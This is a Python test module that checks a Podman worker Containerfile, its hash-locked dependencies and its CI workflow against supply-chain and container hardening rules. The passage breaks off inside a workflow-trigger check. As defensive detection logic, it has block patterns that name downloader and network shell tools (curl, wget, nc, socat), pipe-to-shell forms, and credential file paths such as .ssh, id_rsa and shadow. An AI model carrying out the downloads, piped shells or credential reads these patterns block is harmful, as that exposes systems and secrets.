# SPDX-License-Identifier: Apache-2.0
"""Static security and supply-chain verification for the Tier-2 Podman worker Containerfile (#1231)."""

from __future__ import annotations

import csv
import json
import re
import shlex
from contextlib import suppress
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import pytest
import yaml

from safo import podman

ROOT = Path(__file__).parent.parent
CONTAINERFILE = ROOT / "packaging" / "podman" / "Containerfile.worker-base"
WORKER_LOCK = ROOT / "packaging" / "podman" / "requirements-worker.lock"
DEV_LOCK = ROOT / "requirements-dev.txt"
README = ROOT / "packaging" / "podman" / "README.md"
WORKFLOW = ROOT / ".github" / "workflows" / "container-worker.yml"

_MAX_FILE_BYTES = 1 << 20
_EM_DASH = "\N{EM DASH}"

APPROVED_BASE_NAME = "docker.io/library/python:3.12.15-slim-trixie"
APPROVED_BASE_DIGEST = "sha256:a0f57064cbdcd6285fa45f51237ab0b35ea8ebaed06a1f5973e89e19dfb86704"
APPROVED_BASE_IMAGE = f"{APPROVED_BASE_NAME}@{APPROVED_BASE_DIGEST}"
_EXPECTED_PUSH_EXPR = "${{ github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v') }}"
_EXPECTED_PROBE_CMD = "/usr/local/bin/python3 -I --version"
_EXPECTED_DOCKER_TEST_COMMAND = """set -euo pipefail
ep="$(docker inspect --format '{{json .Config.Entrypoint}}' "$IMAGE")"
if [ "$ep" != "null" ] && [ "$ep" != "[]" ]; then
  echo "Expected empty ENTRYPOINT, got: $ep" >&2
  exit 1
fi
user="$(docker inspect --format '{{.Config.User}}' "$IMAGE")"
if [ "$user" != "10001:10001" ]; then
  echo "Expected USER 10001:10001, got: $user" >&2
  exit 1
fi
docker run --rm \\
  --read-only \\
  --cap-drop=ALL \\
  --security-opt=no-new-privileges:true \\
  --network=none \\
  --tmpfs /tmp:rw,noexec,nosuid,nodev,size=64m \\
  "$IMAGE" /bin/sh -eu -c '
    test "$(id -u)" = "10001"
    test "$(id -g)" = "10001"
    test -d /work && test -d /workspace && test -d /run/safo && test -d /home/worker
    /usr/local/bin/python3 -I --version
    git --version
    ruff --version
    mypy --version
    rg --version
    for forbidden in sudo su ssh gpg gh curl wget pip pip3 pip3.12; do
      if command -v "$forbidden" >/dev/null 2>&1; then
        echo "Forbidden binary present: $forbidden" >&2
        exit 1
      fi
    done
    for py in /usr/local/bin/python3 /opt/venv/bin/python; do
      if "$py" -I -m pip --version >/dev/null 2>&1; then
        echo "Forbidden pip module present in $py" >&2
        exit 1
      fi
      if "$py" -I -m ensurepip --version >/dev/null 2>&1; then
        echo "Forbidden ensurepip module present in $py" >&2
        exit 1
      fi
    done
  '
suid="$(docker run --rm \\
  --user 0:0 \\
  --read-only \\
  --cap-drop=ALL \\
  --cap-add=DAC_READ_SEARCH \\
  --security-opt=no-new-privileges:true \\
  --network=none \\
  "$IMAGE" /usr/bin/find / -xdev -perm /6000 -type f)"
if [ -n "$suid" ]; then
  echo "Unexpected setuid/setgid binaries: $suid" >&2
  exit 1
fi"""
_SETUID_CHMOD_RE = re.compile(r"(?i)\bchmod\b[^;&|\n]*(?:[ugoa]*[+=][rwxXst]*s|\b0*[2467][0-7]{3}\b)")
_EXPECTED_FINAL_RUN_SEGMENTS = [
    ["set", "-eu"],
    ["DEBIAN_FRONTEND=noninteractive", "apt-get", "update"],
    [
        "DEBIAN_FRONTEND=noninteractive",
        "apt-get",
        "install",
        "-y",
        "--no-install-recommends",
        "apt=3.0.4",
        "ca-certificates=20250419+deb13u1",
        "git=1:2.47.3-0+deb13u1",
        "libapt-pkg7.0=3.0.4",
        "libc-bin=2.41-12+deb13u6",
        "libc6=2.41-12+deb13u6",
        "libssl3t64=3.5.10-1~deb13u1",
        "libzstd1=1.5.7+dfsg-1+deb13u1",
        "login.defs=1:4.17.5-0+deb13u1",
        "openssl=3.5.10-1~deb13u1",
        "openssl-provider-legacy=3.5.10-1~deb13u1",
        "passwd=1:4.17.5-0+deb13u1",
        "ripgrep=14.1.1-1+b4",
        "zlib1g=1:1.3.dfsg+really1.3.1-1+deb13u1",
    ],
    [
        "rm",
        "-rf",
        "/var/lib/apt/lists/*",
        "/var/cache/apt/archives/*.deb",
        "/var/cache/apt/archives/partial/*",
        "/var/cache/apt/*.bin",
        "/usr/local/lib/python3.12/ensurepip",
        "/usr/local/lib/python3.12/site-packages/pip",
        "/usr/local/lib/python3.12/site-packages/pip-*.dist-info",
        "/usr/local/bin/pip",
        "/usr/local/bin/pip3",
        "/usr/local/bin/pip3.12",
        "/bin/su",
        "/usr/bin/su",
    ],
    ["groupadd", "-g", "10001", "worker"],
    ["useradd", "-u", "10001", "-g", "10001", "-d", "/home/worker", "-s", "/bin/sh", "-M", "worker"],
    ["mkdir", "-p", "/work", "/workspace", "/run/safo", "/home/worker"],
    ["chown", "10001:10001", "/work", "/workspace", "/run/safo", "/home/worker"],
    ["chmod", "0755", "/work", "/workspace", "/run/safo"],
    ["chmod", "0750", "/home/worker"],
    ["find", "/", "-xdev", "-perm", "/6000", "-type", "f", "-exec", "chmod", "a-s", "{}", "+"],
]


def _run_matches_hardened_final_run(cmd: str) -> bool:
    """Structurally verify the complete final RUN command matches the exact &&-chained hardening sequence."""
    lexer = shlex.shlex(cmd, posix=True, punctuation_chars=";&|")
    lexer.whitespace_split = True
    lexer.commenters = "#"
    try:
        tokens = list(lexer)
    except ValueError:
        return False
    if not tokens:
        return False
    segments: list[list[str]] = [[]]
    for tok in tokens:
        if tok == "&&":
            if not segments[-1]:
                return False
            segments.append([])
        elif tok in {";", "|", "||", "&"}:
            return False
        else:
            segments[-1].append(tok)
    return segments == _EXPECTED_FINAL_RUN_SEGMENTS


def _chmod_sets_special_bits(spec: str) -> bool:
    """Return True if an octal or symbolic chmod spec grants setuid or setgid bits."""
    for clause in spec.split(","):
        part = clause.strip()
        if not part:
            continue
        if re.fullmatch(r"[0-7]+", part):
            if int(part, 8) & 0o6000:
                return True
        elif re.search(r"(?i)[+=][rwxXst]*s", part):
            return True
    return False


_DIGEST_PIN_RE = re.compile(
    r"^(?P<name>(?:[a-z0-9]+(?:[.-][a-z0-9]+)*(?::[0-9]{1,5})?/)?"
    r"[a-z0-9]+(?:(?:[._]|__|-+)[a-z0-9]+)*(?:/[a-z0-9]+(?:(?:[._]|__|-+)[a-z0-9]+)*)*)"
    r"(?::(?P<tag>[A-Za-z0-9_][A-Za-z0-9_.-]{0,127}))?"
    r"@(?P<digest>sha256:[0-9a-f]{64})$"
)
_SECRET_KEY_RE = re.compile(
    r"(?i)(?:^(?:AWS|DOPPLER|GITHUB|GH|OPENAI|ANTHROPIC|GEMINI|SSH|GPG|NPM|PYPI|DOCKER|REGISTRY)_)|"
    r"(?:^|_)(?:TOKEN|SECRET|PASSWORD|PASSWD|PASS|KEY|APIKEY|CREDENTIALS?|AUTH|AUTHORIZATION|"
    r"COOKIE|SESSION|PRIVATE|SIGNING|BEARER|NETRC)(?:_|$)"
)
_SECRET_PATH_RE = re.compile(
    r"(?i)(?:^|/)(?:\.env(?:\.|$)|\.ssh(?:/|$)|\.gnupg(?:/|$)|\.aws(?:/|$)|\.kube(?:/|$)|"
    r"\.docker(?:/|$)|\.netrc$|\.npmrc$|\.pypirc$|id_rsa(?:\.|$)|id_ed25519(?:\.|$)|"
    r"authorized_keys$|known_hosts$|credentials?(?:\.|$)|secrets?(?:\.|$)|"
    r"tokens?(?:\.|$)|passwd$|shadow$|.*\.(?:pem|key|p12|pfx|jks|kdbx)$)"
)
_FORBIDDEN_DOWNLOAD_RE = re.compile(r"(?i)\b(?:curl|wget|fetch|nc|ncat|socat)\b")
_PIPE_TO_SHELL_RE = re.compile(r"(?i)\|\s*(?:env\s+)?(?:/\S+/)?(?:ba|da|a|z|k)?sh\b|\|\s*(?:/\S+/)?python[0-9.]*\b")
_APT_INSTALL_RE = re.compile(r"\bapt-get\s+install\b")
_APT_PKG_PIN_RE = re.compile(r"^[a-z0-9][a-z0-9+.-]*=[A-Za-z0-9.+:~-]+$")
_PIP_INSTALL_RE = re.compile(r"\bpip[0-9.]*\s+install\b")
_USER_NUMERIC_RE = re.compile(r"^(?P<uid>[0-9]+):(?P<gid>[0-9]+)$")
_LOCK_PKG_RE = re.compile(r"^(?P<name>[A-Za-z0-9_.-]+)==(?P<version>[A-Za-z0-9_.+-]+)$")
_LOCK_HASH_RE = re.compile(r"^--hash=sha256:[0-9a-f]{64}$")
_FORBIDDEN_LOCK_OPT_RE = re.compile(
    r"(?:^|\s)(?:--index-url|--extra-index-url|--trusted-host|--find-links|-f|--editable|-e)\b|"
    r"(?:https?|git\+https?|ssh|file)://",
    re.IGNORECASE,
)
_REQUIRED_OCI_LABELS = (
    "org.opencontainers.image.title",
    "org.opencontainers.image.description",
    "org.opencontainers.image.source",
    "org.opencontainers.image.licenses",
    "org.opencontainers.image.vendor",
    "org.opencontainers.image.base.name",
    "org.opencontainers.image.base.digest",
)
_REQUIRED_RO_ENV = {
    "HOME": "/tmp",
    "XDG_CACHE_HOME": "/tmp/.cache",
    "RUFF_CACHE_DIR": "/tmp/.ruff_cache",
    "MYPY_CACHE_DIR": "/tmp/.mypy_cache",
    "PYTHONDONTWRITEBYTECODE": "1",
}
_GYST_CONTAINER_USES_RE = re.compile(
    r"^ChiefGyk3D/git-your-ship-together/\.github/workflows/container-release\.yml@(?P<sha>[0-9a-f]{40})$"
)
_GYST_CONTAINER_LINE_RE = re.compile(
    r"^\s*(?:-\s+)?uses:\s+ChiefGyk3D/git-your-ship-together/\.github/workflows/container-release\.yml@"
    r"(?P<sha>[0-9a-f]{40}) # (?P<version>v\d+\.\d+\.\d+)$"
)
_REQUIRED_WORKFLOW_PERMS = {
    "contents": "read",
    "packages": "write",
    "id-token": "write",
    "attestations": "write",
    "security-events": "write",
}
_EXPECTED_WORKFLOW_PATHS = [
    "packaging/podman/**",
    ".github/workflows/container-worker.yml",
]
_EXPECTED_WORKFLOW_EVENTS = frozenset({"push", "pull_request", "workflow_dispatch"})
_EXPECTED_PUSH_KEYS = frozenset({"branches", "tags", "paths"})
_EXPECTED_PR_KEYS = frozenset({"paths"})
_ALLOWED_RUN_MOUNT_TYPES = frozenset({"bind", "cache", "tmpfs"})
_ALLOWED_RUN_NETWORK_MODES = frozenset({"default", "none"})
_PYTHON_M_PIP_RE = re.compile(r"\bpython[0-9.]*\b(?P<py_flags>[^;&|\n]*)\s-m\s+pip\s+install\b")


class _WorkflowLoader(yaml.SafeLoader):
    """SafeLoader with YAML 1.2 boolean resolution so unquoted `on:` stays a string key."""


_WorkflowLoader.yaml_implicit_resolvers = {
    first_char: [(tag, regexp) for tag, regexp in resolvers if tag != "tag:yaml.org,2002:bool"]
    for first_char, resolvers in yaml.SafeLoader.yaml_implicit_resolvers.items()
}
_WorkflowLoader.add_implicit_resolver(
    "tag:yaml.org,2002:bool",
    re.compile(r"^(?:true|True|TRUE|false|False|FALSE)$"),
    list("tTfF"),
)


def _load_workflow_yaml(text: str) -> Any:
    """Parse workflow YAML without YAML 1.1 on/off/yes/no boolean coercion."""
    return yaml.load(text, Loader=_WorkflowLoader)  # noqa: S506 - SafeLoader subclass


@dataclass(frozen=True)
class Instruction:
    lineno: int
    keyword: str
    args: str


def _parse_kv_pairs(raw: str, *, allow_legacy: bool) -> dict[str, str]:
    """Parse Dockerfile ENV/LABEL key=value pairs (and optional legacy `KEY VALUE` form)."""
    tokens = shlex.split(raw, posix=True)
    if not tokens:
        return {}
    if allow_legacy and "=" not in tokens[0]:
        key = tokens[0]
        value = raw.strip()[len(key) :].strip()
        return {key: value}
    pairs: dict[str, str] = {}
    for token in tokens:
        if "=" not in token:
            raise ValueError(f"malformed key=value token: {token!r}")
        key, value = token.split("=", 1)
        pairs[key] = value
    return pairs


def parse_instructions(text: str) -> list[Instruction]:
    """Parse Containerfile logical instructions while handling continuations and rejecting obfuscation."""
    if len(text.encode("utf-8")) > _MAX_FILE_BYTES:
        raise ValueError("Containerfile exceeds size cap")
    if "\x00" in text:
        raise ValueError("Containerfile contains NUL byte")

    lines = text.replace("\r\n", "\n").replace("\r", "\n").split("\n")
    instructions: list[Instruction] = []
    idx = 0
    seen_instruction = False

    while idx < len(lines):
        raw_line = lines[idx]
        stripped = raw_line.strip()
        if not stripped:
            idx += 1
            continue
        if stripped.startswith("#"):
            if not seen_instruction:
                directive = stripped[1:].strip()
                if directive.lower().startswith("escape="):
                    esc = directive.split("=", 1)[1].strip()
                    if esc != "\\":
                        raise ValueError(f"non-default escape directive rejected: {esc!r}")
            idx += 1
            continue

        seen_instruction = True
        start_lineno = idx + 1
        parts: list[str] = []
        while idx < len(lines):
            current = lines[idx]
            if parts and current.strip().startswith("#"):
                idx += 1
                continue
            rstripped = current.rstrip(" \t")
            if rstripped.endswith("\\"):
                parts.append(rstripped[:-1])
                idx += 1
                continue
            parts.append(current)
            idx += 1
            break

        logical = " ".join(part.strip() for part in parts if part.strip()).strip()
        if not logical:
            continue
        split = logical.split(None, 1)
        keyword = split[0].upper()
        args = split[1].strip() if len(split) > 1 else ""
        instructions.append(Instruction(start_lineno, keyword, args))

    return instructions


def _split_stages(instructions: list[Instruction]) -> list[list[Instruction]]:
    stages: list[list[Instruction]] = []
    for inst in instructions:
        if inst.keyword == "FROM":
            stages.append([inst])
        elif stages:
            stages[-1].append(inst)
        elif inst.keyword != "ARG":
            raise ValueError(f"line {inst.lineno}: instruction {inst.keyword} before FROM")
    return stages


def _extract_from_ref(inst: Instruction) -> str:
    tokens = shlex.split(inst.args, posix=True)
    pos = 0
    while pos < len(tokens) and tokens[pos].startswith("--"):
        pos += 1
    if pos >= len(tokens):
        raise ValueError(f"line {inst.lineno}: FROM missing image reference")
    return tokens[pos]


def _extract_from_alias(inst: Instruction) -> str | None:
    """Return the lowercase stage name declared by `FROM ... AS <name>`, if any."""
    tokens = shlex.split(inst.args, posix=True)
    if len(tokens) >= 3 and tokens[-2].lower() == "as":
        return tokens[-1].lower()
    return None


def _split_leading_flags(raw: str) -> tuple[list[str], str]:
    """Extract leading --flag tokens split on any whitespace, returning (flags, remainder)."""
    args = raw.strip()
    flags: list[str] = []
    while args.startswith("--") and not re.match(r"^--(?:\s|$)", args):
        parts = re.split(r"\s+", args, maxsplit=1)
        flags.append(parts[0])
        args = parts[1].lstrip() if len(parts) > 1 else ""
    return flags, args


def _is_local_stage(source: str, declared_stages: set[str], stage_idx: int) -> bool:
    """Return True iff source refers to a previously declared local build stage."""
    if not source:
        return False
    if source.lower() in declared_stages:
        return True
    return source.isascii() and source.isdigit() and int(source) < stage_idx


def _copy_from_sources(flags: list[str]) -> list[str]:
    """Return all values of COPY --from=<source> flags in order, rejecting variable interpolation."""
    sources: list[str] = []
    for flag in flags:
        if flag.lower().startswith("--from="):
            source = flag.split("=", 1)[1]
            if "$" in source:
                raise ValueError(f"COPY --from must not use variable interpolation: {flag!r}")
            sources.append(source)
    return sources


def _parse_run_mount_options(flag: str) -> list[tuple[str, str]]:
    """Parse BuildKit RUN --mount=<csv k=v,...> options, raising ValueError on malformed or interpolated entries."""
    spec = flag.split("=", 1)[1]
    if "$" in spec:
        raise ValueError(f"RUN --mount must not use variable interpolation: {flag!r}")
    if len(spec) >= 2 and spec[0] == spec[-1] and spec[0] in {'"', "'"}:
        spec = spec[1:-1]
    if not spec:
        raise ValueError(f"empty RUN mount specification {flag!r}")
    rows = list(csv.reader([spec]))
    if len(rows) != 1 or not rows[0]:
        raise ValueError(f"malformed RUN mount specification {flag!r}")
    pairs: list[tuple[str, str]] = []
    for item in rows[0]:
        if "=" not in item:
            raise ValueError(f"malformed RUN mount option {item!r} in {flag!r}")
        key, value = item.split("=", 1)
        pairs.append((key.strip().lower(), value.strip()))
    return pairs


def _extract_copy_info(inst: Instruction) -> tuple[list[str], bool, list[str]]:
    """Return COPY source paths, whether --from= was specified, and all COPY flags."""
    flags, args = _split_leading_flags(inst.args)
    from_stage = any(flag.lower().startswith("--from=") for flag in flags)
    if args.startswith("["):
        parsed = json.loads(args)
        if not isinstance(parsed, list) or len(parsed) < 2 or not all(isinstance(x, str) for x in parsed):
            raise ValueError(f"line {inst.lineno}: malformed JSON COPY")
        return parsed[:-1], from_stage, flags
    tokens = shlex.split(args, posix=True)
    if len(tokens) < 2:
        raise ValueError(f"line {inst.lineno}: COPY requires source and destination")
    return tokens[:-1], from_stage, flags


def _extract_run_command(inst: Instruction) -> tuple[str, list[str]]:
    """Return RUN command string and any leading BuildKit flags."""
    flags, args = _split_leading_flags(inst.args)
    if args.startswith("["):
        parsed = json.loads(args)
        if not isinstance(parsed, list) or not all(isinstance(x, str) for x in parsed):
            raise ValueError(f"line {inst.lineno}: malformed JSON RUN")
        return " ".join(parsed), flags
    return args, flags


def _check_apt_segments(lineno: int, cmd: str, errors: list[str]) -> None:
    if not _APT_INSTALL_RE.search(cmd):
        return
    if "--no-install-recommends" not in cmd:
        errors.append(f"line {lineno}: apt-get install missing --no-install-recommends")
    if "/var/lib/apt/lists/*" not in cmd or "rm -rf" not in cmd:
        errors.append(f"line {lineno}: apt-get install missing /var/lib/apt/lists/* cleanup in same RUN")
    for seg in re.split(r"&&|\|\||;", cmd):
        if not _APT_INSTALL_RE.search(seg):
            continue
        tokens = shlex.split(seg, posix=True)
        try:
            install_idx = tokens.index("install")
        except ValueError:
            continue
        pkgs = [tok for tok in tokens[install_idx + 1 :] if not tok.startswith("-")]
        if not pkgs:
            errors.append(f"line {lineno}: apt-get install lists no packages")
        for pkg in pkgs:
            if not _APT_PKG_PIN_RE.fullmatch(pkg):
                errors.append(f"line {lineno}: unpinned apt package {pkg!r}")


def _check_pip_segments(lineno: int, cmd: str, errors: list[str]) -> None:
    if not _PIP_INSTALL_RE.search(cmd):
        return
    for required_flag in ("--require-hashes", "--only-binary=:all:", "--no-deps", "--no-cache-dir"):
        if required_flag not in cmd:
            errors.append(f"line {lineno}: pip install missing {required_flag}")
    for match in _PYTHON_M_PIP_RE.finditer(cmd):
        py_flags = shlex.split(match.group("py_flags"), posix=True)
        if "-I" not in py_flags:
            errors.append(f"line {lineno}: python -m pip install missing -I isolated mode flag")


def validate_containerfile(
    text: str,
    *,
    approved_bases: frozenset[str] = frozenset({APPROVED_BASE_IMAGE}),
) -> list[str]:
    """Validate a worker Containerfile against Stage 2B security invariants. Returns error messages."""
    errors: list[str] = []
    if _EM_DASH in text:
        errors.append("Containerfile contains forbidden em dash")
    try:
        instructions = parse_instructions(text)
    except ValueError as exc:
        return [str(exc)]

    if not instructions:
        return ["Containerfile is empty"]

    for inst in instructions:
        if inst.keyword == "FROM":
            break
        if inst.keyword == "ARG":
            name = inst.args.split("=", 1)[0].strip()
            if _SECRET_KEY_RE.search(name):
                errors.append(f"line {inst.lineno}: secret-shaped ARG {name!r}")

    try:
        stages = _split_stages(instructions)
    except ValueError as exc:
        return [str(exc)]

    if not stages:
        return ["Containerfile defines no FROM stage"]

    final_base_name = ""
    final_base_digest = ""
    declared_stages: set[str] = set()
    previous_alias: str | None = None
    for stage_idx, stage in enumerate(stages):
        from_inst = stage[0]
        if previous_alias:
            declared_stages.add(previous_alias)
        previous_alias = None
        with suppress(ValueError):
            previous_alias = _extract_from_alias(from_inst)
        try:
            image_ref = _extract_from_ref(from_inst)
        except ValueError as exc:
            errors.append(str(exc))
            continue

        if "$" in image_ref:
            errors.append(f"line {from_inst.lineno}: FROM image must not use variable interpolation")
        match = _DIGEST_PIN_RE.fullmatch(image_ref)
        if not match:
            errors.append(f"line {from_inst.lineno}: FROM image lacks immutable @sha256 digest pin: {image_ref!r}")
        else:
            if match.group("tag") == "latest":
                errors.append(f"line {from_inst.lineno}: FROM image uses forbidden :latest tag")
            elif image_ref not in approved_bases:
                errors.append(f"line {from_inst.lineno}: FROM image is not in approved base allowlist: {image_ref!r}")
            if stage_idx == len(stages) - 1:
                final_base_name = image_ref.split("@", 1)[0]
                final_base_digest = match.group("digest")

        for inst in stage[1:]:
            if inst.keyword == "ADD":
                errors.append(f"line {inst.lineno}: ADD instruction is forbidden; use COPY")
            elif inst.keyword == "ARG":
                name = inst.args.split("=", 1)[0].strip()
                if _SECRET_KEY_RE.search(name):
                    errors.append(f"line {inst.lineno}: secret-shaped ARG {name!r}")
            elif inst.keyword == "ENV":
                try:
                    pairs = _parse_kv_pairs(inst.args, allow_legacy=True)
                except ValueError as exc:
                    errors.append(f"line {inst.lineno}: {exc}")
                    continue
                for key in pairs:
                    if _SECRET_KEY_RE.search(key):
                        errors.append(f"line {inst.lineno}: secret-shaped ENV {key!r}")
            elif inst.keyword == "COPY":
                try:
                    sources, from_other_stage, copy_flags = _extract_copy_info(inst)
                except (ValueError, json.JSONDecodeError) as exc:
                    errors.append(f"line {inst.lineno}: {exc}")
                    continue
                try:
                    copy_sources = _copy_from_sources(copy_flags)
                except ValueError as exc:
                    errors.append(f"line {inst.lineno}: {exc}")
                    copy_sources = []
                if len(copy_sources) > 1:
                    errors.append(f"line {inst.lineno}: COPY specifies duplicate --from= flags: {copy_sources!r}")
                for copy_source in copy_sources:
                    if not _is_local_stage(copy_source, declared_stages, stage_idx):
                        errors.append(
                            f"line {inst.lineno}: COPY --from={copy_source!r} is not a declared local build stage"
                        )
                for flag in copy_flags:
                    if "$" in flag and not flag.lower().startswith("--from="):
                        errors.append(f"line {inst.lineno}: COPY flag must not use variable interpolation: {flag!r}")
                    if flag.lower().startswith("--chmod=") and _chmod_sets_special_bits(flag.split("=", 1)[1]):
                        errors.append(f"line {inst.lineno}: COPY sets setuid/setgid mode via {flag!r}")
                if not from_other_stage:
                    for src in sources:
                        if _SECRET_PATH_RE.search(src):
                            errors.append(f"line {inst.lineno}: COPY of sensitive source path {src!r}")
            elif inst.keyword == "RUN":
                try:
                    cmd, flags = _extract_run_command(inst)
                except (ValueError, json.JSONDecodeError) as exc:
                    errors.append(f"line {inst.lineno}: {exc}")
                    continue
                for flag in flags:
                    lower_flag = flag.lower()
                    if lower_flag.startswith("--mount="):
                        try:
                            mount_opts = _parse_run_mount_options(flag)
                        except ValueError as exc:
                            errors.append(f"line {inst.lineno}: {exc}")
                            continue
                        mount_types = [v.lower() for k, v in mount_opts if k == "type"]
                        if len(mount_types) > 1:
                            errors.append(
                                f"line {inst.lineno}: RUN --mount specifies duplicate type= options: {mount_types!r}"
                            )
                        effective_types = mount_types or ["bind"]
                        for mount_type in effective_types:
                            if mount_type not in _ALLOWED_RUN_MOUNT_TYPES:
                                errors.append(
                                    f"line {inst.lineno}: forbidden RUN mount type {mount_type!r} in {flag!r} "
                                    f"(allowed: {', '.join(sorted(_ALLOWED_RUN_MOUNT_TYPES))})"
                                )
                        mount_froms = [v for k, v in mount_opts if k == "from"]
                        if len(mount_froms) > 1:
                            errors.append(
                                f"line {inst.lineno}: RUN --mount specifies duplicate from= options: {mount_froms!r}"
                            )
                        for mount_from in mount_froms:
                            if not _is_local_stage(mount_from, declared_stages, stage_idx):
                                errors.append(
                                    f"line {inst.lineno}: RUN --mount from={mount_from!r} "
                                    "is not a declared local build stage"
                                )
                    elif "$" in flag:
                        errors.append(f"line {inst.lineno}: RUN flag must not use variable interpolation: {flag!r}")
                    elif lower_flag.startswith("--security=") and lower_flag.split("=", 1)[1] != "sandbox":
                        errors.append(f"line {inst.lineno}: forbidden RUN security mode {flag!r}")
                    elif (
                        lower_flag.startswith("--network=")
                        and lower_flag.split("=", 1)[1] not in _ALLOWED_RUN_NETWORK_MODES
                    ):
                        errors.append(f"line {inst.lineno}: forbidden RUN network mode {flag!r}")
                if _FORBIDDEN_DOWNLOAD_RE.search(cmd):
                    errors.append(f"line {inst.lineno}: forbidden downloader tool in RUN")
                if _PIPE_TO_SHELL_RE.search(cmd):
                    errors.append(f"line {inst.lineno}: pipe-to-shell pattern in RUN")
                if _SETUID_CHMOD_RE.search(cmd):
                    errors.append(f"line {inst.lineno}: setuid/setgid chmod in RUN")
                _check_apt_segments(inst.lineno, cmd, errors)
                _check_pip_segments(inst.lineno, cmd, errors)

    final_stage = stages[-1]
    final_entrypoints = [i for i in final_stage if i.keyword == "ENTRYPOINT"]
    if not final_entrypoints:
        errors.append("final stage missing explicit ENTRYPOINT []")
    else:
        last_ep = final_entrypoints[-1]
        try:
            ep_val = json.loads(last_ep.args)
        except json.JSONDecodeError:
            errors.append(f"line {last_ep.lineno}: ENTRYPOINT must be JSON empty array []")
        else:
            if ep_val != []:
                errors.append(f"line {last_ep.lineno}: ENTRYPOINT must be empty [], got {ep_val!r}")

    final_users = [i for i in final_stage if i.keyword == "USER"]
    if not final_users:
        errors.append("final stage missing explicit non-root numeric USER")
    else:
        last_user = final_users[-1]
        user_match = _USER_NUMERIC_RE.fullmatch(last_user.args.strip())
        if not user_match:
            errors.append(f"line {last_user.lineno}: USER must be numeric <uid>:<gid>, got {last_user.args!r}")
        else:
            uid = int(user_match.group("uid"))
            gid = int(user_match.group("gid"))
            if uid == 0 or gid == 0 or uid < 1000 or gid < 1000 or uid == 65534 or gid == 65534:
                errors.append(f"line {last_user.lineno}: USER {uid}:{gid} is not a dedicated non-root uid:gid")

    default_workdir = podman.PodmanConfig.__dataclass_fields__["container_workdir"].default
    final_workdirs = [i for i in final_stage if i.keyword == "WORKDIR"]
    if not final_workdirs or final_workdirs[-1].args.strip() != default_workdir:
        errors.append("final stage WORKDIR must match PodmanConfig default container_workdir (/work)")

    if any(i.keyword == "VOLUME" for i in final_stage):
        errors.append("final stage must not declare VOLUME")

    file_producing = [(idx, i) for idx, i in enumerate(final_stage[1:], 1) if i.keyword in {"RUN", "COPY", "ADD"}]
    strip_indices: list[int] = []
    for idx, i in file_producing:
        if i.keyword == "RUN":
            with suppress(ValueError, json.JSONDecodeError):
                cmd, _ = _extract_run_command(i)
                if _run_matches_hardened_final_run(cmd):
                    strip_indices.append(idx)
    if not strip_indices:
        errors.append("final stage missing setuid/setgid strip command")
    elif strip_indices[-1] != file_producing[-1][0]:
        errors.append("setuid/setgid strip RUN must follow every file-producing instruction in final stage")

    final_env: dict[str, str] = {}
    for inst in final_stage:
        if inst.keyword == "ENV":
            with suppress(ValueError):
                final_env.update(_parse_kv_pairs(inst.args, allow_legacy=True))
    for key, expected in _REQUIRED_RO_ENV.items():
        if final_env.get(key) != expected:
            errors.append(f"final stage ENV missing required read-only setting {key}={expected}")

    final_labels: dict[str, str] = {}
    for inst in final_stage:
        if inst.keyword == "LABEL":
            try:
                final_labels.update(_parse_kv_pairs(inst.args, allow_legacy=False))
            except ValueError as exc:
                errors.append(f"line {inst.lineno}: {exc}")
    for label in _REQUIRED_OCI_LABELS:
        if not final_labels.get(label):
            errors.append(f"final stage missing required OCI label {label}")
    if final_base_name and final_labels.get("org.opencontainers.image.base.name") != final_base_name:
        errors.append("OCI label org.opencontainers.image.base.name does not match final FROM image")
    if final_base_digest and final_labels.get("org.opencontainers.image.base.digest") != final_base_digest:
        errors.append("OCI label org.opencontainers.image.base.digest does not match final FROM digest")

    return errors


def parse_hash_lock(text: str) -> dict[str, tuple[str, frozenset[str]]]:
    """Parse a pip hash-locked requirements file into {pkg_lower: (version, hashes)}."""
    packages: dict[str, tuple[str, frozenset[str]]] = {}
    current_pkg: str | None = None
    current_ver = ""
    current_hashes: set[str] = set()

    def flush() -> None:
        nonlocal current_pkg, current_ver, current_hashes
        if current_pkg is not None:
            if not current_hashes:
                raise ValueError(f"package {current_pkg}=={current_ver} has no --hash=sha256 entries")
            if current_pkg in packages:
                raise ValueError(f"duplicate package entry: {current_pkg}")
            packages[current_pkg] = (current_ver, frozenset(current_hashes))
            current_pkg = None
            current_ver = ""
            current_hashes = set()

    for lineno, raw in enumerate(text.splitlines(), 1):
        stripped = raw.strip()
        if not stripped or stripped.startswith("#"):
            continue
        if _FORBIDDEN_LOCK_OPT_RE.search(stripped):
            raise ValueError(f"line {lineno}: forbidden lockfile option or URL")
        clean = stripped.rstrip("\\").strip()
        if clean.startswith("--hash="):
            if current_pkg is None:
                raise ValueError(f"line {lineno}: orphan --hash entry")
            if not _LOCK_HASH_RE.fullmatch(clean):
                raise ValueError(f"line {lineno}: invalid sha256 hash format: {clean!r}")
            current_hashes.add(clean)
            continue
        flush()
        spec = re.sub(r"\[[^\]]+\]", "", clean)
        match = _LOCK_PKG_RE.fullmatch(spec)
        if not match:
            raise ValueError(f"line {lineno}: requirement is not strictly pinned with ==: {clean!r}")
        current_pkg = match.group("name").lower()
        current_ver = match.group("version")
    flush()
    return packages


def validate_worker_lock(worker_text: str, dev_text: str) -> list[str]:
    """Verify worker lockfile is hash-locked, includes ruff+mypy, and matches requirements-dev.txt."""
    errors: list[str] = []
    if _EM_DASH in worker_text:
        errors.append("requirements-worker.lock contains forbidden em dash")
    try:
        worker_pkgs = parse_hash_lock(worker_text)
    except ValueError as exc:
        return [str(exc)]
    dev_pkgs = parse_hash_lock(dev_text)
    for required in ("ruff", "mypy"):
        if required not in worker_pkgs:
            errors.append(f"requirements-worker.lock missing required package {required}")
    for pkg, (version, hashes) in worker_pkgs.items():
        if pkg not in dev_pkgs:
            errors.append(f"worker lock package {pkg}=={version} is absent from requirements-dev.txt")
            continue
        dev_ver, dev_hashes = dev_pkgs[pkg]
        if version != dev_ver:
            errors.append(f"worker lock version drift for {pkg}: {version} != {dev_ver}")
        if hashes != dev_hashes:
            errors.append(f"worker lock hash mismatch for {pkg}=={version}")
    return errors


def _validate_workflow_triggers(doc: dict[Any, Any], errors: list[str]) -> None:
    """Validate workflow `on:` triggers, branches, tags, and path filters."""
    on_cfg = doc.get("on")
    if not isinstance(on_cfg, dict):
        errors.append("container workflow must define an `on:` trigger mapping")
        return
    trigger_keys = set(on_cfg.keys())
    if "pull_request_target" in trigger_keys:
        errors.append("container workflow must not trigger on pull_request_target")
    if "workflow_run" in trigger_keys:
        errors.append("container workflow must not trigger on workflow_run")
